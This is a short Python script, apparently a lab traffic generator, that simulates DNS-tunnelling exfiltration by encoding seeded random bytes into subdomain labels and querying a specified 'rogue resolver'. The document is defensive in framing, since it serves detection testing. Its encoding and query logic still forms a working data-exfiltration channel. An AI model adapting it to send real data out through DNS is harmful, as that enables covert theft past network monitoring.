"""DNS tunnelling: 'stolen' data encoded in unique sub-domain labels, sent to a rogue resolver.

  dns_tunnel.py --server IP --duration S --rate QPS --domain D [--encoding hex|b32]
                [--label-len N] [--bytes-per-query B] [--qtypes TXT|A,AAAA,CNAME,MX] [--seed N]
Each query uses a fresh UDP socket (new source port) like typical tunnelling tools. Payload bytes,
query ids and query types come from a seeded RNG (reproducible).
"""

import argparse
import base64
import random
import sys
import time

sys.path.insert(0, "/lab")
from labnet import udp_exchange  # noqa: E402
from labnet import dns_query  # noqa: E402

QTYPES = {"A": 1, "CNAME": 5, "MX": 15, "TXT": 16, "AAAA": 28, "NULL": 10}

p = argparse.ArgumentParser()
p.add_argument("--server", required=True)
p.add_argument("--duration", type=float, required=True)
p.add_argument("--rate", type=float, required=True)
p.add_argument("--domain", required=True)
p.add_argument("--encoding", choices=["hex", "b32"], default="hex")
p.add_argument("--label-len", type=int, default=60)
p.add_argument("--bytes-per-query", type=int, default=60)
p.add_argument("--qtypes", default="TXT")
p.add_argument("--seed", type=int, default=1)
a = p.parse_args()
rng = random.Random(a.seed)
qtypes = [QTYPES[q.strip().upper()] for q in a.qtypes.split(",")]

deadline = time.time() + a.duration
n = 0
while time.time() < deadline:
    data = bytes(rng.getrandbits(8) for _ in range(a.bytes_per_query))
    enc = data.hex() if a.encoding == "hex" else base64.b32encode(data).decode().rstrip("=").lower()
    labels = [enc[i : i + a.label_len] for i in range(0, len(enc), a.label_len)]
    name = ".".join(labels + [f"s{n}", a.domain])
    udp_exchange(a.server, 53, dns_query(rng.randint(0, 0xFFFF), name, rng.choice(qtypes)), timeout=1.0)
    n += 1
    time.sleep(1.0 / a.rate)
print(f"dns queries sent: {n} ({a.encoding}, label {a.label_len}, {a.qtypes}, {a.domain})")
